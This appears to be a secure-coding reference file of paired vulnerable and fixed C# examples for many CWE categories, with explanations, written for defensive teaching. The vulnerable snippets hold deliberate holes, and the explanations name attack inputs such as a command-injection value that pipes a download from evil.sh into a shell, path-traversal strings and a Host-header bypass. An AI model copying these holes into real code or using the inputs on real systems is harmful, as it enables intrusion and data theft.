---
id: csharp
name: C#
ext: cs
order: 4
frameworks: ASP.NET Core 8, EF Core, System.Diagnostics.Process
memoryNote: The CLR checks bounds and manages memory, but C# has explicit escape hatches — unsafe code, pointers, stackalloc, Marshal and ArrayPool — where classic memory bugs return. The memory-safety examples use exactly those features.
---

# CWE-79
applicability: native
context: ASP.NET Core minimal API

## Vulnerable
```csharp
app.MapGet("/greet", (string name) =>
>>>     Results.Content($"<h1>Hello, {name}!</h1>", "text/html"));
```

## Secure
```csharp
using System.Text.Encodings.Web;

app.MapGet("/greet", (string name) =>
+++     Results.Content($"<h1>Hello, {HtmlEncoder.Default.Encode(name)}!</h1>", "text/html"));

// In Razor views, @name is encoded automatically — avoid @Html.Raw(userInput).
```

## Why
The interpolated string becomes HTML as-is. `?name=<script>...</script>` executes in the visitor's browser.

## Fix
`HtmlEncoder` encodes the value for an HTML context. Razor does this for every `@expression` by default; `Html.Raw` and `MarkupString` switch it off.

# CWE-89
applicability: native
context: EF Core

## Vulnerable
```csharp
app.MapGet("/users", (AppDb db, string username) =>
>>>     db.Users.FromSqlRaw($"SELECT * FROM Users WHERE Username = '{username}'").ToList());
```

## Secure
```csharp
app.MapGet("/users", (AppDb db, string username) =>
+++     db.Users.FromSql($"SELECT * FROM Users WHERE Username = {username}").ToList());

// Or simply use LINQ:  db.Users.Where(u => u.Username == username).ToList()
```

## Why
`FromSqlRaw` receives an already-built string, so `' OR 1=1 --` becomes SQL. The two lines look almost identical — which is why this bug is so easy to write.

## Fix
`FromSql` (EF Core 7+) takes a `FormattableString` and turns each `{value}` into a real SQL parameter. With ADO.NET, use `SqlCommand.Parameters.AddWithValue` or Dapper parameters.

# CWE-352
applicability: native
context: ASP.NET Core MVC

## Vulnerable
```csharp
builder.Services.AddControllersWithViews();

public class AccountController : Controller
{
    [HttpPost, Authorize]
>>>     public async Task<IActionResult> ChangeEmail([FromForm] string email)
    {
        await _users.SetEmailAsync(User.Identity!.Name!, email);
        return RedirectToAction("Index");
    }
}
```

## Secure
```csharp
builder.Services.AddControllersWithViews(options =>
+++     options.Filters.Add(new AutoValidateAntiforgeryTokenAttribute()));   // all unsafe verbs

builder.Services.ConfigureApplicationCookie(o =>
+++     o.Cookie.SameSite = SameSiteMode.Lax);

public class AccountController : Controller
{
    [HttpPost, Authorize]
    public async Task<IActionResult> ChangeEmail([FromForm] string email)
    {
        await _users.SetEmailAsync(User.Identity!.Name!, email);
        return RedirectToAction("Index");
    }
}
// Razor <form method="post"> tag helpers emit the __RequestVerificationToken field automatically.
```

## Why
MVC controller actions don't validate antiforgery tokens unless you ask them to. A malicious page can auto-submit a form to `ChangeEmail` using the victim's auth cookie.

## Fix
Register `AutoValidateAntiforgeryTokenAttribute` globally so every POST/PUT/PATCH/DELETE needs a valid token, and set `SameSite` on the auth cookie.

# CWE-862
applicability: native
context: ASP.NET Core controllers

## Vulnerable
```csharp
[ApiController, Route("api/users")]
[Authorize]
public class UserAdminController : ControllerBase
{
    [HttpDelete("{id:int}")]
>>>     public async Task<IActionResult> Delete(int id)
    {
        await _users.DeleteAsync(id);
        return NoContent();
    }
}
```

## Secure
```csharp
[ApiController, Route("api/users")]
+++ [Authorize(Roles = "Admin")]
public class UserAdminController : ControllerBase
{
    [HttpDelete("{id:int}")]
    public async Task<IActionResult> Delete(int id)
    {
        await _users.DeleteAsync(id);
        return NoContent();
    }
}
```

## Why
`[Authorize]` only requires *a* signed-in user. Every regular user can delete accounts by calling the API directly.

## Fix
Require the right role or policy (`[Authorize(Policy = "CanManageUsers")]`) for the whole admin controller.

# CWE-787
applicability: limited
context: unsafe pointers

## Vulnerable
```csharp
private readonly byte[] _record = new byte[16];

public unsafe void SetField(int offset, ReadOnlySpan<byte> value)
{
    fixed (byte* p = _record)
    {
        for (int i = 0; i < value.Length; i++)
>>>             p[offset + i] = value[i];          // no bounds check on raw pointers
    }
}
```

## Secure
```csharp
private readonly byte[] _record = new byte[16];

public void SetField(int offset, ReadOnlySpan<byte> value)
{
+++     if ((uint)offset > (uint)_record.Length || value.Length > _record.Length - offset)
+++         throw new ArgumentOutOfRangeException(nameof(offset));
+++     value.CopyTo(_record.AsSpan(offset));       // Span is bounds-checked
}
```

## Why
Inside `unsafe` code the CLR doesn't check pointer arithmetic. A large `offset` writes beyond the array into the managed heap, corrupting other objects.

## Fix
Use `Span<T>`, which is bounds-checked and still fast, and validate offset + length explicitly. Keep `unsafe` out of code that handles untrusted input.

# CWE-22
applicability: native
context: ASP.NET Core minimal API

## Vulnerable
```csharp
const string BaseDir = "/srv/app/files";

app.MapGet("/download", (string file) =>
>>>     Results.File(Path.Combine(BaseDir, file)));
```

## Secure
```csharp
static readonly string BaseDir = Path.GetFullPath("/srv/app/files") + Path.DirectorySeparatorChar;

app.MapGet("/download", (string file) =>
{
+++     string full = Path.GetFullPath(Path.Combine(BaseDir, file));
+++     if (!full.StartsWith(BaseDir, StringComparison.Ordinal) || !File.Exists(full))
+++         return Results.NotFound();
    return Results.File(full, "application/octet-stream");
});
```

## Why
`../../etc/passwd` climbs out of the folder, and `Path.Combine` *returns the second argument unchanged* if it's rooted (`/etc/passwd` or `C:\Windows\...`).

## Fix
`GetFullPath` resolves `..` segments; the prefix check (with a trailing separator) confirms the result is inside the base directory. `GetFullPath` only works on the path text and doesn't follow symlinks, so don't let untrusted users create links inside the base directory.

# CWE-416
applicability: limited
context: ArrayPool<T>

## Vulnerable
```csharp
public async Task HandleAsync(Stream stream)
{
    byte[] buffer = ArrayPool<byte>.Shared.Rent(4096);
    int n = await stream.ReadAsync(buffer);
>>>     ArrayPool<byte>.Shared.Return(buffer);             // back in the pool...
>>>     await ProcessAsync(buffer.AsMemory(0, n));        // ...but still in use
}
```

## Secure
```csharp
public async Task HandleAsync(Stream stream)
{
    byte[] buffer = ArrayPool<byte>.Shared.Rent(4096);
    try
    {
        int n = await stream.ReadAsync(buffer);
        await ProcessAsync(buffer.AsMemory(0, n));
    }
    finally
    {
+++         ArrayPool<byte>.Shared.Return(buffer, clearArray: true);  // after the last use
    }
}
```

## Why
After `Return`, another request can `Rent` the same array and overwrite it while `ProcessAsync` is still reading — data from two users gets mixed. It's use-after-free semantics in safe code.

## Fix
Return pooled arrays in a `finally` block after their final use, and clear them if they held sensitive data.

# CWE-125
applicability: limited
context: ArrayPool<T> over-read

## Vulnerable
```csharp
app.MapPost("/echo", async (HttpRequest req, HttpResponse res) =>
{
    int len = int.Parse(req.Headers["X-Length"]!);
    byte[] buf = ArrayPool<byte>.Shared.Rent(len);      // may be LARGER than len
    await req.Body.ReadAsync(buf.AsMemory(0, len));
>>>     await res.Body.WriteAsync(buf);                     // whole array: stale pooled data
    ArrayPool<byte>.Shared.Return(buf);
});
```

## Secure
```csharp
app.MapPost("/echo", async (HttpRequest req, HttpResponse res) =>
{
    if (!int.TryParse(req.Headers["X-Length"], out int len) || len is < 0 or > 64 * 1024)
        return Results.BadRequest();
    byte[] buf = ArrayPool<byte>.Shared.Rent(len);
    try
    {
        int read = await req.Body.ReadAtLeastAsync(buf.AsMemory(0, len), len, throwOnEndOfStream: false);
+++         await res.Body.WriteAsync(buf.AsMemory(0, read));   // only bytes we actually received
    }
    finally { ArrayPool<byte>.Shared.Return(buf, clearArray: true); }
    return Results.Empty;
});
```

## Why
`Rent(len)` returns an array of *at least* `len` bytes, previously used by other requests. Writing the whole array — or `len` bytes when fewer arrived — leaks that old data.

## Fix
Only ever use the slice you filled (`AsMemory(0, read)`), validate declared lengths, and clear sensitive pooled buffers on return.

# CWE-78
applicability: native
context: System.Diagnostics.Process

## Vulnerable
```csharp
app.MapGet("/ping", (string host) =>
{
>>>     var psi = new ProcessStartInfo("/bin/sh", $"-c \"ping -c 1 {host}\"")
        { RedirectStandardOutput = true };
    using var p = Process.Start(psi)!;
    return p.StandardOutput.ReadToEnd();
});
```

## Secure
```csharp
var hostname = new Regex("^[A-Za-z0-9][A-Za-z0-9.-]{0,252}$", RegexOptions.Compiled);

app.MapGet("/ping", (string host) =>
{
+++     if (!hostname.IsMatch(host)) return Results.BadRequest();
+++     var psi = new ProcessStartInfo("ping") { RedirectStandardOutput = true, UseShellExecute = false };
+++     foreach (var arg in new[] { "-c", "1", "--", host }) psi.ArgumentList.Add(arg);
    using var p = Process.Start(psi)!;
    return Results.Text(p.StandardOutput.ReadToEnd());
});
```

## Why
The shell interprets `host`, so `8.8.8.8; cat /etc/passwd` or `$(curl evil.sh|sh)` runs arbitrary commands. (On Windows, `cmd.exe /c` has the same problem with `&` and `|`.)

## Fix
Start the program directly and add each argument via `ArgumentList` (no shell, no quoting problems). Validate with an allow-list and use `--`.

# CWE-94
applicability: native
context: Roslyn scripting

## Vulnerable
```csharp
using Microsoft.CodeAnalysis.CSharp.Scripting;

app.MapPost("/calc", async (CalcRequest req) =>
>>>     await CSharpScript.EvaluateAsync<object>(req.Expression));
```

## Secure
```csharp
using System.Data;

var arithmetic = new Regex(@"^[0-9+\-*/(). ]{1,200}$", RegexOptions.Compiled);

app.MapPost("/calc", (CalcRequest req) =>
{
+++     if (!arithmetic.IsMatch(req.Expression)) return Results.BadRequest();
+++     var result = new DataTable().Compute(req.Expression, null);   // arithmetic only
    return Results.Ok(new { result });
});
```

## Why
Roslyn compiles and runs real C#: `System.IO.File.ReadAllText("/etc/shadow")` or `System.Diagnostics.Process.Start(...)` executes on your server.

## Fix
Never compile user input. Restrict input to an arithmetic allow-list and evaluate it with a limited evaluator (or a small parser of your own) that cannot call methods.

# CWE-120
applicability: limited
context: unsafe Buffer.MemoryCopy

## Vulnerable
```csharp
private readonly byte[] _nameField = new byte[32];

public unsafe void SetName(byte[] name)
{
    fixed (byte* src = name)
    fixed (byte* dst = _nameField)
    {
>>>         Buffer.MemoryCopy(src, dst, name.Length, name.Length);   // "destination size" = source size
    }
}
```

## Secure
```csharp
private readonly byte[] _nameField = new byte[32];

public void SetName(ReadOnlySpan<byte> name)
{
+++     if (name.Length > _nameField.Length)
+++         throw new ArgumentException("name too long", nameof(name));
    _nameField.AsSpan().Clear();
+++     name.CopyTo(_nameField);           // throws instead of overflowing
}
```

## Why
`MemoryCopy` has a destination-size parameter precisely to prevent overflows — passing the *source* length defeats it, so a long name writes past the 32-byte field.

## Fix
Check sizes against the destination and use `Span<T>.CopyTo`, which throws if the destination is too small.

# CWE-434
applicability: native
context: ASP.NET Core IFormFile

## Vulnerable
```csharp
app.MapPost("/avatar", async (IFormFile avatar) =>
{
>>>     var path = Path.Combine("wwwroot/uploads", avatar.FileName);
    await using var fs = File.Create(path);
    await avatar.CopyToAsync(fs);
    return Results.Ok();
}).DisableAntiforgery();
```

## Secure
```csharp
var signatures = new Dictionary<string, byte[]>
{
    [".png"] = new byte[] { 0x89, 0x50, 0x4E, 0x47 },
    [".jpg"] = new byte[] { 0xFF, 0xD8, 0xFF },
};
const string UploadDir = "/srv/app/uploads";            // outside wwwroot

app.MapPost("/avatar", async (IFormFile avatar) =>
{
+++     if (avatar.Length is 0 or > 2_000_000) return Results.BadRequest();
+++     var ext = Path.GetExtension(avatar.FileName).ToLowerInvariant();
+++     if (!signatures.TryGetValue(ext, out var magic)) return Results.BadRequest();

    var header = new byte[magic.Length];
    await using (var s = avatar.OpenReadStream()) await s.ReadExactlyAsync(header);
+++     if (!header.SequenceEqual(magic)) return Results.BadRequest();

+++     var path = Path.Combine(UploadDir, $"{Guid.NewGuid():N}{ext}");
    await using var fs = File.Create(path);
    await avatar.CopyToAsync(fs);
    return Results.Ok();
});
```

## Why
Files land in `wwwroot` under the attacker's chosen name — `.html`/`.svg` become stored XSS on your domain, and `FileName` can contain path segments.

## Fix
Allow-list extensions, verify magic bytes, limit size, generate the file name and store outside `wwwroot`. Serve files through an endpoint that sets a safe `Content-Type`.

# CWE-476
applicability: native
context: EF Core + nullable reference types

## Vulnerable
```csharp
app.MapGet("/users/{id:int}/city", async (int id, AppDb db) =>
{
    var user = await db.Users.Include(u => u.Address).FirstOrDefaultAsync(u => u.Id == id);
>>>     return user.Address.City;            // NullReferenceException when not found
});
```

## Secure
```csharp
#nullable enable

app.MapGet("/users/{id:int}/city", async (int id, AppDb db) =>
{
    var user = await db.Users.Include(u => u.Address).FirstOrDefaultAsync(u => u.Id == id);
+++     return user?.Address is { } address
+++         ? Results.Ok(address.City)
+++         : Results.NotFound();
});
```

## Why
`FirstOrDefaultAsync` returns `null` for unknown IDs. The dereference throws, so attackers can generate 500s (and noisy logs) at will.

## Fix
Enable nullable reference types — the compiler then warns about this exact line — and handle the "not found" case explicitly.

# CWE-121
applicability: limited
context: stackalloc in unsafe code

## Vulnerable
```csharp
public static unsafe string Normalize(string input)
{
    char* buf = stackalloc char[256];
    int i = 0;
    foreach (char c in input)
>>>         buf[i++] = char.ToLowerInvariant(c);      // > 256 chars smashes the stack
    return new string(buf, 0, i);
}
```

## Secure
```csharp
public static string Normalize(string input)
{
+++     Span<char> buf = input.Length <= 256
+++         ? stackalloc char[256]                    // small: stack
+++         : new char[input.Length];                 // large: heap
    int i = 0;
    foreach (char c in input)
        buf[i++] = char.ToLowerInvariant(c);        // Span indexing is bounds-checked
    return new string(buf[..i]);
}
```

## Why
A pointer to `stackalloc` memory has no length. Input longer than 256 characters overwrites the stack frame, including the return address — a true stack buffer overflow in C#.

## Fix
Assign `stackalloc` to a `Span<T>` (safe, no `unsafe` keyword needed) and fall back to the heap for large inputs.

# CWE-502
applicability: native
context: Newtonsoft.Json TypeNameHandling

## Vulnerable
```csharp
var settings = new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All };

app.MapPost("/session/restore", async (HttpRequest req) =>
{
    var body = await new StreamReader(req.Body).ReadToEndAsync();
>>>     var state = JsonConvert.DeserializeObject<object>(body, settings);
    return Results.Ok(state);
});
```

## Secure
```csharp
public record UiState(string Theme);

app.MapPost("/session/restore", async (HttpRequest req) =>
{
+++     var state = await JsonSerializer.DeserializeAsync<UiState>(req.Body, JsonSerializerOptions.Web);   // System.Text.Json
+++     var theme = state?.Theme == "dark" ? "dark" : "light";
    return Results.Ok(new { theme });
});
```

## Why
`TypeNameHandling.All` lets the JSON choose which .NET type to instantiate via `$type`. Gadget types (e.g. `ObjectDataProvider`) execute code during deserialization. `BinaryFormatter` has the same flaw; since .NET 9 its in-box implementation always throws (it still works in .NET Framework and via an unsupported compatibility package).

## Fix
Deserialize into a fixed, concrete type with `System.Text.Json` (no type metadata). `JsonSerializerOptions.Web` (.NET 9+) applies ASP.NET Core's defaults, so the JSON key `theme` binds to `Theme`. If you need polymorphism, use `[JsonDerivedType]` with an explicit allow-list.

# CWE-122
applicability: limited
context: Marshal / native interop

## Vulnerable
```csharp
public static IntPtr ToNativeUtf8(string s)
{
    byte[] bytes = Encoding.UTF8.GetBytes(s);
>>>     IntPtr ptr = Marshal.AllocHGlobal(bytes.Length);
    Marshal.Copy(bytes, 0, ptr, bytes.Length);
>>>     Marshal.WriteByte(ptr, bytes.Length, 0);      // NUL terminator: 1 byte past the end
    return ptr;
}
```

## Secure
```csharp
public static IntPtr ToNativeUtf8(string s)
{
+++     return Marshal.StringToCoTaskMemUTF8(s);       // allocates and terminates correctly
}

// Or, by hand:  IntPtr ptr = Marshal.AllocHGlobal(bytes.Length + 1);
```

## Why
The native heap block is exactly `bytes.Length` long, but the terminator is written at index `bytes.Length` — one byte past it. Off-by-one heap overflows corrupt allocator metadata.

## Fix
Use the framework's marshalling helpers, or include the terminator in the size calculation.

# CWE-863
applicability: native
context: ASP.NET Core authorization policies

## Vulnerable
```csharp
builder.Services.AddAuthorization(options =>
>>>     options.AddPolicy("AdminOnly", p => p.RequireClaim("role")));   // any role passes!

app.MapPost("/admin/promote/{id:int}", (int id, UserService users) => users.PromoteAsync(id))
   .RequireAuthorization("AdminOnly");
```

## Secure
```csharp
builder.Services.AddAuthorization(options =>
+++     options.AddPolicy("AdminOnly", p => p.RequireRole("admin")));

app.MapPost("/admin/promote/{id:int}", (int id, UserService users) => users.PromoteAsync(id))
   .RequireAuthorization("AdminOnly");
```

## Why
`RequireClaim("role")` only checks that the claim *exists*. A user whose role is `"customer"` satisfies the "AdminOnly" policy.

## Fix
Require the specific value (`RequireRole("admin")` or `RequireClaim("role", "admin")`) and add tests that call the endpoint with each non-admin role.

# CWE-20
applicability: native
context: ASP.NET Core + DataAnnotations

## Vulnerable
```csharp
public record AddToCart(int ProductId, int Quantity);

[HttpPost("cart")]
public async Task<IActionResult> Add(AddToCart req)
{
    var product = await _db.Products.FindAsync(req.ProductId);
>>>     await _cart.AddAsync(UserId, product!, req.Quantity, product!.Price * req.Quantity);
    return Ok();
}
```

## Secure
```csharp
public record AddToCart(
    [Range(1, int.MaxValue)] int ProductId,
+++     [Range(1, 100)] int Quantity);

[ApiController]                       // returns 400 automatically when validation fails
public class CartController : ControllerBase
{
    [HttpPost("cart")]
    public async Task<IActionResult> Add(AddToCart req)
    {
        var product = await _db.Products.FindAsync(req.ProductId);
+++         if (product is null) return NotFound();
        await _cart.AddAsync(UserId, product, req.Quantity, product.Price * req.Quantity);
        return Ok();
    }
}
```

## Why
A negative or zero quantity is accepted, producing negative totals, and an unknown product ID crashes with a null reference.

## Fix
Declare constraints with DataAnnotations (or FluentValidation); `[ApiController]` enforces them before your code runs. Check lookups for `null`.

# CWE-284
applicability: native
context: ASP.NET Core RequireHost

## Vulnerable
```csharp
app.MapGet("/admin/metrics", (MetricsService m) => m.Collect())
>>>    .RequireHost("localhost");       // matches the Host header — which the client sends
```

## Secure
```csharp
builder.Services.AddAuthorization(o =>
    o.AddPolicy("Ops", p => p.RequireRole("ops")));

app.MapGet("/admin/metrics", (MetricsService m) => m.Collect())
+++    .RequireAuthorization("Ops");
```

## Why
`RequireHost` is routing, not security: it compares against the HTTP `Host` header. `curl -H "Host: localhost" https://yourapp/admin/metrics` gets in.

## Fix
Use real authentication and authorization for sensitive endpoints. Restrict by network as an additional layer, at the infrastructure level.

# CWE-200
applicability: native
context: ASP.NET Core

## Vulnerable
```csharp
var app = builder.Build();
>>> app.UseDeveloperExceptionPage();               // also in production

app.MapGet("/api/me", async (ClaimsPrincipal user, AppDb db) =>
>>>     await db.Users.SingleAsync(u => u.Email == user.Identity!.Name));   // whole entity
```

## Secure
```csharp
var app = builder.Build();
if (app.Environment.IsDevelopment())
    app.UseDeveloperExceptionPage();
else
+++     app.UseExceptionHandler("/error");          // generic message, details only in logs

public record UserView(int Id, string Name, string Email);

app.MapGet("/api/me", async (ClaimsPrincipal user, AppDb db) =>
    await db.Users.Where(u => u.Email == user.Identity!.Name)
+++         .Select(u => new UserView(u.Id, u.Name, u.Email))
        .SingleAsync());
```

## Why
The developer exception page shows stack traces, source snippets, headers and cookies. Returning the EF entity serializes everything, including `PasswordHash` and security stamps.

## Fix
Only enable detailed errors in Development, and project entities into response DTOs that list the allowed fields.

# CWE-306
applicability: native
context: ASP.NET Core minimal API

## Vulnerable
```csharp
builder.Services.AddAuthentication().AddCookie();
builder.Services.AddAuthorization();

>>> app.MapPost("/internal/reset-config", (ConfigService c) => c.ResetToDefaults());
```

## Secure
```csharp
builder.Services.AddAuthentication().AddCookie();
builder.Services.AddAuthorization(o =>
+++     o.FallbackPolicy = new AuthorizationPolicyBuilder()
+++         .RequireAuthenticatedUser().Build());      // every endpoint requires login by default

app.MapPost("/internal/reset-config", (ConfigService c) => c.ResetToDefaults())
   .RequireAuthorization(p => p.RequireRole("admin"));

app.MapGet("/health", () => "ok").AllowAnonymous();   // public endpoints opt out explicitly
```

## Why
Adding authentication services doesn't protect endpoints by itself. This endpoint has no authorization metadata, so anyone can call it.

## Fix
Set a `FallbackPolicy` that requires an authenticated user, making protection the default. Mark the few public endpoints with `AllowAnonymous()`.

# CWE-918
applicability: native
context: HttpClient + SocketsHttpHandler

## Vulnerable
```csharp
app.MapPost("/preview", async (PreviewRequest req, HttpClient http) =>
{
>>>     var html = await http.GetStringAsync(req.Url);
    return Results.Ok(new { title = ExtractTitle(html) });
});
```

## Secure
```csharp
static bool IsPublic(IPAddress ip)
{
    if (ip.IsIPv4MappedToIPv6) ip = ip.MapToIPv4();
    if (IPAddress.IsLoopback(ip) || ip.IsIPv6LinkLocal || ip.IsIPv6SiteLocal || ip.IsIPv6UniqueLocal)
        return false;
    var b = ip.GetAddressBytes();
    return ip.AddressFamily != AddressFamily.InterNetwork || !(
        b[0] is 0 or 10 or 127 || b[0] >= 224 ||
        (b[0] == 169 && b[1] == 254) || (b[0] == 172 && b[1] is >= 16 and <= 31) ||
        (b[0] == 192 && b[1] == 168) || (b[0] == 100 && b[1] is >= 64 and <= 127));
}

var handler = new SocketsHttpHandler
{
    AllowAutoRedirect = false,
+++     ConnectCallback = async (ctx, ct) =>          // validate the IP we actually connect to
    {
        var addrs = await Dns.GetHostAddressesAsync(ctx.DnsEndPoint.Host, ct);
+++         if (addrs.Length == 0 || !addrs.All(IsPublic))
+++             throw new HttpRequestException("Destination not allowed");
        var socket = new Socket(SocketType.Stream, ProtocolType.Tcp) { NoDelay = true };
        await socket.ConnectAsync(addrs[0], ctx.DnsEndPoint.Port, ct);
        return new NetworkStream(socket, ownsSocket: true);
    }
};
var safeHttp = new HttpClient(handler) { Timeout = TimeSpan.FromSeconds(5) };
```

## Why
Users can make the server request `http://169.254.169.254/` (cloud metadata), `http://localhost:8080/admin` or any internal host.

## Fix
Checking the IP inside `ConnectCallback` validates the address the socket really connects to, which also defeats DNS-rebinding tricks. Disable automatic redirects and restrict schemes to http/https.

# CWE-77
applicability: native
context: Process.Start (argument injection)

## Vulnerable
```csharp
app.MapPost("/import", (ImportRequest req) =>
{
    var dest = Directory.CreateTempSubdirectory("import").FullName;
    var psi = new ProcessStartInfo("git") { UseShellExecute = false };
>>>     foreach (var a in new[] { "clone", req.RepoUrl, dest }) psi.ArgumentList.Add(a);
    Process.Start(psi)!.WaitForExit();
});
```

## Secure
```csharp
var repoUrl = new Regex(@"^https://github\.com/[\w.-]+/[\w.-]+(\.git)?$", RegexOptions.Compiled);

app.MapPost("/import", (ImportRequest req) =>
{
+++     if (!repoUrl.IsMatch(req.RepoUrl)) return Results.BadRequest();
    var dest = Directory.CreateTempSubdirectory("import").FullName;
    var psi = new ProcessStartInfo("git") { UseShellExecute = false };
+++     foreach (var a in new[] { "clone", "--", req.RepoUrl, dest }) psi.ArgumentList.Add(a);
    using var p = Process.Start(psi)!;
    if (!p.WaitForExit(TimeSpan.FromMinutes(2))) p.Kill(entireProcessTree: true);
    return Results.Ok();
});
```

## Why
`ArgumentList` prevents shell injection, but git still parses options: `--upload-pack=calc.exe` as the "URL" makes git execute a program.

## Fix
Validate the value's format and insert `--` so git treats it strictly as a repository argument.

# CWE-639
applicability: native
context: EF Core

## Vulnerable
```csharp
app.MapGet("/invoices/{id:int}", async (int id, AppDb db) =>
>>>     await db.Invoices.FindAsync(id) is { } inv ? Results.Ok(inv) : Results.NotFound())
   .RequireAuthorization();
```

## Secure
```csharp
app.MapGet("/invoices/{id:int}", async (int id, ClaimsPrincipal user, AppDb db) =>
{
    var userId = user.FindFirstValue(ClaimTypes.NameIdentifier);
+++     var inv = await db.Invoices.FirstOrDefaultAsync(i => i.Id == id && i.OwnerId == userId);
    return inv is null ? Results.NotFound() : Results.Ok(inv);
}).RequireAuthorization();
```

## Why
Being logged in is the only requirement, so any user can read invoice 1, 2, 3, ... by changing the URL.

## Fix
Filter by the owner in the query itself (EF Core global query filters work well for multi-tenant apps).

# CWE-770
applicability: native
context: ASP.NET Core rate limiting

## Vulnerable
```csharp
app.MapGet("/api/items", (AppDb db, int take = 50) =>
>>>     db.Items.OrderBy(i => i.Id).Take(take).ToListAsync());
```

## Secure
```csharp
using Microsoft.AspNetCore.RateLimiting;

+++ builder.Services.AddRateLimiter(o => o.AddFixedWindowLimiter("api", w =>
+++ {
+++     w.PermitLimit = 60;
+++     w.Window = TimeSpan.FromMinutes(1);
+++ }));
var app = builder.Build();
app.UseRateLimiter();

app.MapGet("/api/items", (AppDb db, int take = 50, int skip = 0) =>
+++     db.Items.OrderBy(i => i.Id).Skip(Math.Max(skip, 0)).Take(Math.Clamp(take, 1, 100)).ToListAsync())
   .RequireRateLimiting("api");
```

## Why
`?take=100000000` loads the full table into memory, and nothing stops a client from repeating that request thousands of times.

## Fix
Clamp page sizes and use the built-in rate limiter. Kestrel's `MaxRequestBodySize` caps uploads too.

# CWE-798
applicability: native
context: ASP.NET Core

## Vulnerable
```csharp
public class PaymentsClient
{
>>>     private const string ApiKey = "pk_prod_7f3a9c2e41b84d0f";
    private readonly HttpClient _http;

    public PaymentsClient(HttpClient http)
    {
        _http = http;
        _http.DefaultRequestHeaders.Add("X-Api-Key", ApiKey);
    }
}
```

## Secure
```csharp
public class PaymentsClient
{
    private readonly HttpClient _http;

+++     public PaymentsClient(HttpClient http, IOptions<PaymentsOptions> options)
    {
+++         var apiKey = options.Value.ApiKey
+++             ?? throw new InvalidOperationException("Payments:ApiKey is not configured");
        _http = http;
        _http.DefaultRequestHeaders.Add("X-Api-Key", apiKey);
    }
}

// Program.cs: user-secrets in development, Azure Key Vault in production
// builder.Configuration.AddAzureKeyVault(vaultUri, new DefaultAzureCredential());
// builder.Services.Configure<PaymentsOptions>(builder.Configuration.GetSection("Payments"));
```

## Why
A `const string` is compiled into the assembly's metadata, so ILSpy or `strings` on the DLL shows the key, as does the Git history. Every environment shares one key, and rotating it requires a new build.

## Fix
The key comes from configuration: `dotnet user-secrets` locally (stored outside the project folder) and Azure Key Vault in production, reached with a managed identity so no secret is needed to fetch the secret. The constructor throws if the key is missing.

# CWE-915
applicability: native
context: ASP.NET Core 8, EF Core

## Vulnerable
```csharp
[HttpPut("api/me")]
public async Task<IActionResult> UpdateProfile()
{
    var user = await _db.Users.FindAsync(User.GetId());
>>>     await TryUpdateModelAsync(user);      // binds every property it finds
    await _db.SaveChangesAsync();
    return Ok(user);
}

public class AppUser
{
    public int Id { get; set; }
    public string DisplayName { get; set; } = "";
    public string Bio { get; set; } = "";
    public bool IsAdmin { get; set; }
    public decimal CreditBalance { get; set; }
}
```

## Secure
```csharp
+++ public record ProfileUpdate([MaxLength(50)] string DisplayName,
+++                             [MaxLength(500)] string Bio);

[HttpPut("api/me")]
+++ public async Task<IActionResult> UpdateProfile([FromBody] ProfileUpdate input)
{
    var user = await _db.Users.FindAsync(User.GetId());
+++     user!.DisplayName = input.DisplayName;
+++     user.Bio = input.Bio;
    await _db.SaveChangesAsync();
    return Ok(new { user.DisplayName, user.Bio });
}
```

## Why
`TryUpdateModelAsync` without a list of properties binds every public setter on `AppUser` from the form or route values, so adding `IsAdmin=true&CreditBalance=10000` to the request changes them. Accepting the entity itself as an action parameter (`[FromBody] AppUser`) has the same problem.

## Fix
The action takes a `ProfileUpdate` record with only the editable fields and copies them explicitly, so binding can't reach `IsAdmin` or `CreditBalance`. If you must use `TryUpdateModelAsync`, pass the allowed properties (`u => u.DisplayName, u => u.Bio`), but a separate input model is easier to review.
